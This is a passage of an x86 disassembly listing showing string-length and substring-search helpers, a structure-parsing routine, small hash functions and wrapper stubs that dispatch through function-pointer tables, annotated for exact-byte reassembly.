00002440: 0f b6 c2                   movzx eax, dl
00002443: 5b                         pop ebx
00002444: 5e                         pop esi
00002445: 29 c8                      sub eax, ecx
00002447: c3                         ret
00002448: 90                         nop
00002449: 90                         nop
0000244a: 90                         nop
0000244b: 90                         nop
0000244c: 90                         nop
0000244d: 90                         nop
0000244e: 90                         nop
0000244f: 90                         nop
00002450: 8b 54 24 04                mov edx, dword ptr [esp + 4]
00002454: 31 c0                      xor eax, eax
00002456: 85 d2                      test edx, edx
00002458: 74 16                      je 0x2470
0000245a: 80 3a 00                   cmp byte ptr [edx], 0
0000245d: 74 19                      je 0x2478
0000245f: 90                         nop
00002460: 83 c0 01                   add eax, 1
00002463: 80 3c 02 00                cmp byte ptr [edx + eax], 0
00002467: 75 f7                      jne 0x2460
00002469: c3                         ret
0000246a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002470: c3                         ret
00002471: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002478: c3                         ret
00002479: 90                         nop
0000247a: 90                         nop
0000247b: 90                         nop
0000247c: 90                         nop
0000247d: 90                         nop
0000247e: 90                         nop
0000247f: 90                         nop
00002480: 56                         push esi
00002481: 53                         push ebx
00002482: 8b 4c 24 0c                mov ecx, dword ptr [esp + 0xc]
00002486: 8b 5c 24 10                mov ebx, dword ptr [esp + 0x10]
0000248a: 85 c9                      test ecx, ecx
0000248c: 74 42                      je 0x24d0
0000248e: 85 db                      test ebx, ebx
00002490: 74 3e                      je 0x24d0
00002492: 0f b6 33                   movzx esi, byte ptr [ebx]
00002495: 89 c8                      mov eax, ecx
00002497: 89 f2                      mov edx, esi
00002499: 84 d2                      test dl, dl
0000249b: 75 06                      jne 0x24a3
0000249d: eb 2b                      jmp 0x24ca
0000249f: 90                         nop
000024a0: 83 c1 01                   add ecx, 1
000024a3: 0f b6 01                   movzx eax, byte ptr [ecx]
000024a6: 84 c0                      test al, al
000024a8: 74 26                      je 0x24d0
000024aa: 89 f2                      mov edx, esi
000024ac: 38 c2                      cmp dl, al
000024ae: 75 f0                      jne 0x24a0
000024b0: 31 c0                      xor eax, eax
000024b2: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024b8: 38 14 01                   cmp byte ptr [ecx + eax], dl
000024bb: 75 e3                      jne 0x24a0
000024bd: 83 c0 01                   add eax, 1
000024c0: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
000024c4: 84 d2                      test dl, dl
000024c6: 75 f0                      jne 0x24b8
000024c8: 89 c8                      mov eax, ecx
000024ca: 5b                         pop ebx
000024cb: 5e                         pop esi
000024cc: c3                         ret
000024cd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024d0: 31 c0                      xor eax, eax
000024d2: 5b                         pop ebx
000024d3: 5e                         pop esi
000024d4: c3                         ret
000024d5: 90                         nop
000024d6: 90                         nop
000024d7: 90                         nop
000024d8: 90                         nop
000024d9: 90                         nop
000024da: 90                         nop
000024db: 90                         nop
000024dc: 90                         nop
000024dd: 90                         nop
000024de: 90                         nop
000024df: 90                         nop
000024e0: 8b 44 24 04                mov eax, dword ptr [esp + 4]
000024e4: 85 c0                      test eax, eax
000024e6: 74 08                      je 0x24f0
000024e8: e9 13 00 00 00             jmp 0x2500   ; GAS-encoding override (exact bytes)
000024ed: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024f0: 31 c0                      xor eax, eax
000024f2: c3                         ret
000024f3: 90                         nop
000024f4: 90                         nop
000024f5: 90                         nop
000024f6: 90                         nop
000024f7: 90                         nop
000024f8: 90                         nop
000024f9: 90                         nop
000024fa: 90                         nop
000024fb: 90                         nop
000024fc: 90                         nop
000024fd: 90                         nop
000024fe: 90                         nop
000024ff: 90                         nop
00002500: 66 83 38 00                cmp word ptr [eax], 0
00002504: 74 3f                      je 0x2545
00002506: 31 d2                      xor edx, edx
00002508: eb 26                      jmp 0x2530
0000250a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002510: 66 83 7c 50 04 00          cmp word ptr [eax + edx*2 + 4], 0
00002516: 8d 4a 02                   lea ecx, [edx + 2]
00002519: 74 20                      je 0x253b
0000251b: 66 83 7c 50 06 00          cmp word ptr [eax + edx*2 + 6], 0
00002521: 8d 4a 03                   lea ecx, [edx + 3]
00002524: 74 15                      je 0x253b
00002526: 83 c2 04                   add edx, 4
00002529: 66 83 3c 50 00             cmp word ptr [eax + edx*2], 0
0000252e: 74 10                      je 0x2540
00002530: 66 83 7c 50 02 00          cmp word ptr [eax + edx*2 + 2], 0
00002536: 8d 4a 01                   lea ecx, [edx + 1]
00002539: 75 d5                      jne 0x2510
0000253b: 89 c8                      mov eax, ecx
0000253d: c3                         ret
0000253e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002540: 89 d1                      mov ecx, edx
00002542: 89 c8                      mov eax, ecx
00002544: c3                         ret
00002545: 31 c9                      xor ecx, ecx
00002547: eb f2                      jmp 0x253b
00002549: 90                         nop
0000254a: 90                         nop
0000254b: 90                         nop
0000254c: 90                         nop
0000254d: 90                         nop
0000254e: 90                         nop
0000254f: 90                         nop
00002550: 55                         push ebp
00002551: 57                         push edi
00002552: 56                         push esi
00002553: 53                         push ebx
00002554: 83 ec 1c                   sub esp, 0x1c
00002557: 8b 6c 24 34                mov ebp, dword ptr [esp + 0x34]
0000255b: 8b 74 24 30                mov esi, dword ptr [esp + 0x30]
0000255f: c7 44 24 04 34 00 00 00    mov dword ptr [esp + 4], 0x34
00002567: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
0000256e: e8 9d f0 ff ff             call 0x1610
00002573: 8b 55 04                   mov edx, dword ptr [ebp + 4]
00002576: 89 c3                      mov ebx, eax
00002578: 8b 45 00                   mov eax, dword ptr [ebp]
0000257b: 89 53 04                   mov dword ptr [ebx + 4], edx
0000257e: 89 03                      mov dword ptr [ebx], eax
00002580: 8b 45 08                   mov eax, dword ptr [ebp + 8]
00002583: 89 43 08                   mov dword ptr [ebx + 8], eax
00002586: 8b 45 0c                   mov eax, dword ptr [ebp + 0xc]
00002589: 89 43 0c                   mov dword ptr [ebx + 0xc], eax
0000258c: 85 c0                      test eax, eax
0000258e: 0f 85 fc 00 00 00          jne 0x2690
00002594: bf 11 00 00 00             mov edi, 0x11
00002599: 01 ef                      add edi, ebp
0000259b: 8b 07                      mov eax, dword ptr [edi]
0000259d: 89 43 14                   mov dword ptr [ebx + 0x14], eax
000025a0: 8b 47 04                   mov eax, dword ptr [edi + 4]
000025a3: 89 43 18                   mov dword ptr [ebx + 0x18], eax
000025a6: 8b 47 08                   mov eax, dword ptr [edi + 8]
000025a9: 89 43 1c                   mov dword ptr [ebx + 0x1c], eax
000025ac: 85 c0                      test eax, eax
000025ae: 0f 85 b4 00 00 00          jne 0x2668
000025b4: b8 0d 00 00 00             mov eax, 0xd
000025b9: 01 c7                      add edi, eax
000025bb: 8b 07                      mov eax, dword ptr [edi]
000025bd: 89 43 24                   mov dword ptr [ebx + 0x24], eax
000025c0: 85 c0                      test eax, eax
000025c2: 75 7c                      jne 0x2640
000025c4: b8 05 00 00 00             mov eax, 5
000025c9: 01 c7                      add edi, eax
000025cb: 8b 07                      mov eax, dword ptr [edi]
000025cd: 89 43 2c                   mov dword ptr [ebx + 0x2c], eax
000025d0: 85 c0                      test eax, eax
000025d2: 75 34                      jne 0x2608
000025d4: 0f b6 47 05                movzx eax, byte ptr [edi + 5]
000025d8: 89 86 28 01 00 00          mov dword ptr [esi + 0x128], eax
000025de: 85 c0                      test eax, eax
000025e0: 74 19                      je 0x25fb
000025e2: ba 06 00 00 00             mov edx, 6
000025e7: 01 fa                      add edx, edi
000025e9: 89 44 24 04                mov dword ptr [esp + 4], eax
000025ed: 89 14 24                   mov dword ptr [esp], edx
000025f0: e8 1b f0 ff ff             call 0x1610
000025f5: 89 86 2c 01 00 00          mov dword ptr [esi + 0x12c], eax
000025fb: 83 c4 1c                   add esp, 0x1c
000025fe: 89 d8                      mov eax, ebx
00002600: 5b                         pop ebx
00002601: 5e                         pop esi
00002602: 5f                         pop edi
00002603: 5d                         pop ebp
00002604: c3                         ret
00002605: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002608: 89 44 24 04                mov dword ptr [esp + 4], eax
0000260c: 8d 47 04                   lea eax, [edi + 4]
0000260f: 89 04 24                   mov dword ptr [esp], eax
00002612: e8 f9 ef ff ff             call 0x1610
00002617: 8b 53 2c                   mov edx, dword ptr [ebx + 0x2c]
0000261a: 89 43 30                   mov dword ptr [ebx + 0x30], eax
0000261d: 85 d2                      test edx, edx
0000261f: 74 b3                      je 0x25d4
00002621: 0f b6 44 17 04             movzx eax, byte ptr [edi + edx + 4]
00002626: 83 c2 05                   add edx, 5
00002629: 89 86 28 01 00 00          mov dword ptr [esi + 0x128], eax
0000262f: 85 c0                      test eax, eax
00002631: 75 b4                      jne 0x25e7
00002633: 83 c4 1c                   add esp, 0x1c
00002636: 89 d8                      mov eax, ebx
00002638: 5b                         pop ebx
00002639: 5e                         pop esi
0000263a: 5f                         pop edi
0000263b: 5d                         pop ebp
0000263c: c3                         ret
0000263d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002640: 89 44 24 04                mov dword ptr [esp + 4], eax
00002644: 8d 47 04                   lea eax, [edi + 4]
00002647: 89 04 24                   mov dword ptr [esp], eax
0000264a: e8 c1 ef ff ff             call 0x1610
0000264f: 89 43 28                   mov dword ptr [ebx + 0x28], eax
00002652: 8b 43 24                   mov eax, dword ptr [ebx + 0x24]
00002655: 85 c0                      test eax, eax
00002657: 0f 84 67 ff ff ff          je 0x25c4
0000265d: 83 c0 04                   add eax, 4
00002660: e9 64 ff ff ff             jmp 0x25c9
00002665: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002668: 89 44 24 04                mov dword ptr [esp + 4], eax
0000266c: 8d 47 0c                   lea eax, [edi + 0xc]
0000266f: 89 04 24                   mov dword ptr [esp], eax
00002672: e8 99 ef ff ff             call 0x1610
00002677: 89 43 20                   mov dword ptr [ebx + 0x20], eax
0000267a: 8b 43 1c                   mov eax, dword ptr [ebx + 0x1c]
0000267d: 85 c0                      test eax, eax
0000267f: 0f 84 2f ff ff ff          je 0x25b4
00002685: 83 c0 0c                   add eax, 0xc
00002688: e9 2c ff ff ff             jmp 0x25b9
0000268d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002690: 89 44 24 04                mov dword ptr [esp + 4], eax
00002694: 8d 45 10                   lea eax, [ebp + 0x10]
00002697: 89 04 24                   mov dword ptr [esp], eax
0000269a: e8 71 ef ff ff             call 0x1610
0000269f: 8b 7b 0c                   mov edi, dword ptr [ebx + 0xc]
000026a2: 89 43 10                   mov dword ptr [ebx + 0x10], eax
000026a5: 85 ff                      test edi, edi
000026a7: 0f 84 e7 fe ff ff          je 0x2594
000026ad: 83 c7 10                   add edi, 0x10
000026b0: e9 e4 fe ff ff             jmp 0x2599
000026b5: 90                         nop
000026b6: 90                         nop
000026b7: 90                         nop
000026b8: 90                         nop
000026b9: 90                         nop
000026ba: 90                         nop
000026bb: 90                         nop
000026bc: 90                         nop
000026bd: 90                         nop
000026be: 90                         nop
000026bf: 90                         nop
000026c0: 0f be 44 24 08             movsx eax, byte ptr [esp + 8]
000026c5: 03 44 24 04                add eax, dword ptr [esp + 4]
000026c9: 89 c2                      mov edx, eax
000026cb: c1 e8 08                   shr eax, 8
000026ce: 01 d0                      add eax, edx
000026d0: 89 c2                      mov edx, eax
000026d2: c1 e2 07                   shl edx, 7
000026d5: 31 d0                      xor eax, edx
000026d7: c3                         ret
000026d8: 90                         nop
000026d9: 90                         nop
000026da: 90                         nop
000026db: 90                         nop
000026dc: 90                         nop
000026dd: 90                         nop
000026de: 90                         nop
000026df: 90                         nop
000026e0: 0f b6 44 24 08             movzx eax, byte ptr [esp + 8]
000026e5: 03 44 24 04                add eax, dword ptr [esp + 4]
000026e9: 89 c2                      mov edx, eax
000026eb: c1 e8 08                   shr eax, 8
000026ee: 01 d0                      add eax, edx
000026f0: 89 c2                      mov edx, eax
000026f2: c1 e2 07                   shl edx, 7
000026f5: 31 d0                      xor eax, edx
000026f7: c3                         ret
000026f8: 90                         nop
000026f9: 90                         nop
000026fa: 90                         nop
000026fb: 90                         nop
000026fc: 90                         nop
000026fd: 90                         nop
000026fe: 90                         nop
000026ff: 90                         nop
00002700: 53                         push ebx
00002701: 83 ec 18                   sub esp, 0x18
00002704: 8b 5c 24 20                mov ebx, dword ptr [esp + 0x20]
00002708: e8 03 eb ff ff             call 0x1210
0000270d: 85 c0                      test eax, eax
0000270f: 75 0c                      jne 0x271d
00002711: 0f b7 83 90 00 00 00       movzx eax, word ptr [ebx + 0x90]
00002718: 66 85 c0                   test ax, ax
0000271b: 75 23                      jne 0x2740
0000271d: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
00002721: 89 44 24 04                mov dword ptr [esp + 4], eax
00002725: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00002729: 89 04 24                   mov dword ptr [esp], eax
0000272c: ff 93 8c 00 00 00          call dword ptr [ebx + 0x8c]
00002732: 83 ec 08                   sub esp, 8
00002735: 83 c4 18                   add esp, 0x18
00002738: 5b                         pop ebx
00002739: c3                         ret
0000273a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002740: 8b 93 94 00 00 00          mov edx, dword ptr [ebx + 0x94]
00002746: 89 44 24 08                mov dword ptr [esp + 8], eax
0000274a: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
0000274e: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
00002752: 89 44 24 04                mov dword ptr [esp + 4], eax
00002756: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
0000275a: 89 04 24                   mov dword ptr [esp], eax
0000275d: e8 f3 d8 ff ff             call 0x55
00002762: 83 c4 18                   add esp, 0x18
00002765: 5b                         pop ebx
00002766: c3                         ret
00002767: 90                         nop
00002768: 90                         nop
00002769: 90                         nop
0000276a: 90                         nop
0000276b: 90                         nop
0000276c: 90                         nop
0000276d: 90                         nop
0000276e: 90                         nop
0000276f: 90                         nop
00002770: 53                         push ebx
00002771: 83 ec 28                   sub esp, 0x28
00002774: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002778: e8 93 ea ff ff             call 0x1210
0000277d: 85 c0                      test eax, eax
0000277f: 75 0c                      jne 0x278d
00002781: 0f b7 83 a8 00 00 00       movzx eax, word ptr [ebx + 0xa8]
00002788: 66 85 c0                   test ax, ax
0000278b: 75 43                      jne 0x27d0
0000278d: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
00002791: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00002795: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002799: 89 44 24 10                mov dword ptr [esp + 0x10], eax
0000279d: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000027a1: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000027a5: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000027a9: 89 44 24 08                mov dword ptr [esp + 8], eax
000027ad: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
000027b1: 89 44 24 04                mov dword ptr [esp + 4], eax
000027b5: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000027b9: 89 04 24                   mov dword ptr [esp], eax
000027bc: ff 93 a4 00 00 00          call dword ptr [ebx + 0xa4]
000027c2: 83 ec 18                   sub esp, 0x18
000027c5: 83 c4 28                   add esp, 0x28
000027c8: 5b                         pop ebx
000027c9: c3                         ret
000027ca: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000027d0: 8b 93 ac 00 00 00          mov edx, dword ptr [ebx + 0xac]
000027d6: 89 44 24 18                mov dword ptr [esp + 0x18], eax
000027da: 8b 44 24 48                mov eax, dword ptr [esp + 0x48]
000027de: 89 54 24 1c                mov dword ptr [esp + 0x1c], edx
000027e2: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000027e6: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
000027ea: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000027ee: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000027f2: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000027f6: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000027fa: 89 44 24 08                mov dword ptr [esp + 8], eax
000027fe: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002802: 89 44 24 04                mov dword ptr [esp + 4], eax
00002806: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
0000280a: 89 04 24                   mov dword ptr [esp], eax
0000280d: e8 11 d8 ff ff             call 0x23
00002812: 83 c4 28                   add esp, 0x28
00002815: 5b                         pop ebx
00002816: c3                         ret
00002817: 90                         nop
00002818: 90                         nop
00002819: 90                         nop
0000281a: 90                         nop
0000281b: 90                         nop
0000281c: 90                         nop
0000281d: 90                         nop
0000281e: 90                         nop
0000281f: 90                         nop
00002820: 53                         push ebx
00002821: 83 ec 48                   sub esp, 0x48
00002824: 8b 5c 24 50                mov ebx, dword ptr [esp + 0x50]
00002828: e8 e3 e9 ff ff             call 0x1210
0000282d: 85 c0                      test eax, eax
0000282f: 75 09                      jne 0x283a
00002831: 0f b7 43 78                movzx eax, word ptr [ebx + 0x78]
00002835: 66 85 c0                   test ax, ax
00002838: 75 66                      jne 0x28a0
0000283a: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
0000283e: 89 44 24 28                mov dword ptr [esp + 0x28], eax
00002842: 8b 44 24 78                mov eax, dword ptr [esp + 0x78]
00002846: 89 44 24 24                mov dword ptr [esp + 0x24], eax
0000284a: 8b 44 24 74                mov eax, dword ptr [esp + 0x74]
0000284e: 89 44 24 20                mov dword ptr [esp + 0x20], eax
00002852: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
00002856: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
0000285a: 8b 44 24 6c                mov eax, dword ptr [esp + 0x6c]
0000285e: 89 44 24 18                mov dword ptr [esp + 0x18], eax
00002862: 8b 44 24 68                mov eax, dword ptr [esp + 0x68]
00002866: 89 44 24 14                mov dword ptr [esp + 0x14], eax
0000286a: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
0000286e: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002872: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
00002876: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000287a: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
0000287e: 89 44 24 08                mov dword ptr [esp + 8], eax
00002882: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
00002886: 89 44 24 04                mov dword ptr [esp + 4], eax
0000288a: 8b 44 24 54                mov eax, dword ptr [esp + 0x54]
0000288e: 89 04 24                   mov dword ptr [esp], eax
00002891: ff 53 74                   call dword ptr [ebx + 0x74]
00002894: 83 ec 2c                   sub esp, 0x2c
00002897: 83 c4 48                   add esp, 0x48
0000289a: 5b                         pop ebx
0000289b: c3                         ret
0000289c: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000028a0: 8b 53 7c                   mov edx, dword ptr [ebx + 0x7c]
000028a3: 89 44 24 2c                mov dword ptr [esp + 0x2c], eax
000028a7: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
000028ab: 89 54 24 30                mov dword ptr [esp + 0x30], edx
000028af: 89 44 24 28                mov dword ptr [esp + 0x28], eax
000028b3: 8b 44 24 78                mov eax, dword ptr [esp + 0x78]
000028b7: 89 44 24 24                mov dword ptr [esp + 0x24], eax
000028bb: 8b 44 24 74                mov eax, dword ptr [esp + 0x74]
000028bf: 89 44 24 20                mov dword ptr [esp + 0x20], eax
000028c3: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
000028c7: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
000028cb: 8b 44 24 6c                mov eax, dword ptr [esp + 0x6c]
000028cf: 89 44 24 18                mov dword ptr [esp + 0x18], eax
000028d3: 8b 44 24 68                mov eax, dword ptr [esp + 0x68]
000028d7: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000028db: 8b 44 24 64                mov eax, dword ptr [esp + 0x64]
000028df: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000028e3: 8b 44 24 60                mov eax, dword ptr [esp + 0x60]
000028e7: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000028eb: 8b 44 24 5c                mov eax, dword ptr [esp + 0x5c]
000028ef: 89 44 24 08                mov dword ptr [esp + 8], eax
000028f3: 8b 44 24 58                mov eax, dword ptr [esp + 0x58]
000028f7: 89 44 24 04                mov dword ptr [esp + 4], eax
000028fb: 8b 44 24 54                mov eax, dword ptr [esp + 0x54]
000028ff: 89 04 24                   mov dword ptr [esp], eax
00002902: e8 3a d7 ff ff             call 0x41
00002907: 83 c4 48                   add esp, 0x48
0000290a: 5b                         pop ebx
0000290b: c3                         ret
0000290c: 90                         nop
0000290d: 90                         nop
0000290e: 90                         nop
0000290f: 90                         nop
00002910: 53                         push ebx
00002911: 83 ec 18                   sub esp, 0x18
00002914: 8b 5c 24 20                mov ebx, dword ptr [esp + 0x20]
00002918: e8 f3 e8 ff ff             call 0x1210
0000291d: 85 c0                      test eax, eax
0000291f: 75 0c                      jne 0x292d
00002921: 0f b7 83 d8 00 00 00       movzx eax, word ptr [ebx + 0xd8]
00002928: 66 85 c0                   test ax, ax
0000292b: 75 23                      jne 0x2950
0000292d: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
00002931: 89 44 24 04                mov dword ptr [esp + 4], eax
00002935: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00002939: 89 04 24                   mov dword ptr [esp], eax
0000293c: ff 93 d4 00 00 00          call dword ptr [ebx + 0xd4]
00002942: 83 ec 08                   sub esp, 8
00002945: 83 c4 18                   add esp, 0x18
00002948: 5b                         pop ebx
00002949: c3                         ret
0000294a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002950: 8b 93 dc 00 00 00          mov edx, dword ptr [ebx + 0xdc]
00002956: 89 44 24 08                mov dword ptr [esp + 8], eax
0000295a: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
0000295e: 89 54 24 0c                mov dword ptr [esp + 0xc], edx
00002962: 89 44 24 04                mov dword ptr [esp + 4], eax
00002966: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
0000296a: 89 04 24                   mov dword ptr [esp], eax
0000296d: e8 ed d6 ff ff             call 0x5f
00002972: 83 c4 18                   add esp, 0x18
00002975: 5b                         pop ebx
00002976: c3                         ret
00002977: 90                         nop
00002978: 90                         nop
00002979: 90                         nop
0000297a: 90                         nop
0000297b: 90                         nop
0000297c: 90                         nop
0000297d: 90                         nop
0000297e: 90                         nop
0000297f: 90                         nop
00002980: 53                         push ebx
00002981: 83 ec 28                   sub esp, 0x28
00002984: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002988: e8 83 e8 ff ff             call 0x1210
0000298d: 85 c0                      test eax, eax
0000298f: 75 0c                      jne 0x299d
00002991: 0f b7 83 9c 00 00 00       movzx eax, word ptr [ebx + 0x9c]
00002998: 66 85 c0                   test ax, ax
0000299b: 75 3b                      jne 0x29d8
0000299d: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
000029a1: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000029a5: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000029a9: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000029ad: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000029b1: 89 44 24 08                mov dword ptr [esp + 8], eax
000029b5: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
000029b9: 89 44 24 04                mov dword ptr [esp + 4], eax
000029bd: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
000029c1: 89 04 24                   mov dword ptr [esp], eax
000029c4: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
000029ca: 83 ec 14                   sub esp, 0x14
000029cd: 83 c4 28                   add esp, 0x28
000029d0: 5b                         pop ebx
000029d1: c3                         ret
000029d2: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
000029d8: 8b 93 a0 00 00 00          mov edx, dword ptr [ebx + 0xa0]
000029de: 89 44 24 14                mov dword ptr [esp + 0x14], eax
000029e2: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
000029e6: 89 54 24 18                mov dword ptr [esp + 0x18], edx
000029ea: 89 44 24 10                mov dword ptr [esp + 0x10], eax
000029ee: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
000029f2: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
000029f6: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
000029fa: 89 44 24 08                mov dword ptr [esp + 8], eax
000029fe: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002a02: 89 44 24 04                mov dword ptr [esp + 4], eax
00002a06: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002a0a: 89 04 24                   mov dword ptr [esp], eax
00002a0d: e8 25 d6 ff ff             call 0x37
00002a12: 83 c4 28                   add esp, 0x28
00002a15: 5b                         pop ebx
00002a16: c3                         ret
00002a17: 90                         nop
00002a18: 90                         nop
00002a19: 90                         nop
00002a1a: 90                         nop
00002a1b: 90                         nop
00002a1c: 90                         nop
00002a1d: 90                         nop
00002a1e: 90                         nop
00002a1f: 90                         nop
00002a20: 53                         push ebx
00002a21: 83 ec 28                   sub esp, 0x28
00002a24: 8b 5c 24 30                mov ebx, dword ptr [esp + 0x30]
00002a28: e8 e3 e7 ff ff             call 0x1210
00002a2d: 85 c0                      test eax, eax
00002a2f: 75 0c                      jne 0x2a3d
00002a31: 0f b7 83 84 00 00 00       movzx eax, word ptr [ebx + 0x84]
00002a38: 66 85 c0                   test ax, ax
00002a3b: 75 3b                      jne 0x2a78
00002a3d: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002a41: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002a45: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002a49: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002a4d: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002a51: 89 44 24 08                mov dword ptr [esp + 8], eax
00002a55: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002a59: 89 44 24 04                mov dword ptr [esp + 4], eax
00002a5d: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002a61: 89 04 24                   mov dword ptr [esp], eax
00002a64: ff 93 80 00 00 00          call dword ptr [ebx + 0x80]
00002a6a: 83 ec 14                   sub esp, 0x14
00002a6d: 83 c4 28                   add esp, 0x28
00002a70: 5b                         pop ebx
00002a71: c3                         ret
00002a72: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002a78: 8b 93 88 00 00 00          mov edx, dword ptr [ebx + 0x88]
00002a7e: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00002a82: 8b 44 24 44                mov eax, dword ptr [esp + 0x44]
00002a86: 89 54 24 18                mov dword ptr [esp + 0x18], edx
00002a8a: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00002a8e: 8b 44 24 40                mov eax, dword ptr [esp + 0x40]
00002a92: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00002a96: 8b 44 24 3c                mov eax, dword ptr [esp + 0x3c]
00002a9a: 89 44 24 08                mov dword ptr [esp + 8], eax
00002a9e: 8b 44 24 38                mov eax, dword ptr [esp + 0x38]
00002aa2: 89 44 24 04                mov dword ptr [esp + 4], eax
00002aa6: 8b 44 24 34                mov eax, dword ptr [esp + 0x34]
00002aaa: 89 04 24                   mov dword ptr [esp], eax
00002aad: e8 99 d5 ff ff             call 0x4b
00002ab2: 83 c4 28                   add esp, 0x28
00002ab5: 5b                         pop ebx
00002ab6: c3                         ret
00002ab7: 90                         nop
00002ab8: 90                         nop
00002ab9: 90                         nop
00002aba: 90                         nop
00002abb: 90                         nop
00002abc: 90                         nop
00002abd: 90                         nop
00002abe: 90                         nop
00002abf: 90                         nop
00002ac0: 53                         push ebx
00002ac1: 83 ec 18                   sub esp, 0x18
00002ac4: 8b 5c 24 20                mov ebx, dword ptr [esp + 0x20]
00002ac8: e8 43 e7 ff ff             call 0x1210
00002acd: 85 c0                      test eax, eax
00002acf: 75 0c                      jne 0x2add
00002ad1: 0f b7 83 e4 00 00 00       movzx eax, word ptr [ebx + 0xe4]
00002ad8: 66 85 c0                   test ax, ax
00002adb: 75 23                      jne 0x2b00
00002add: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
00002ae1: 89 44 24 04                mov dword ptr [esp + 4], eax
00002ae5: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00002ae9: 89 04 24                   mov dword ptr [esp], eax
00002aec: ff 93 e0 00 00 00          call dword ptr [ebx + 0xe0]
00002af2: 83 ec 08                   sub esp, 8
00002af5: 83 c4 18                   add esp, 0x18
00002af8: 5b                         pop ebx
00002af9: c3                         ret
00002afa: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002b00: 8b 93 e8 00 00 00          mov edx, dword ptr [ebx + 0xe8]
00002b06: 89 44 24 08                mov dword ptr [esp + 8], eax
00002b0a: 8b 44 24 28                mov eax, dword ptr [esp + 0x28]
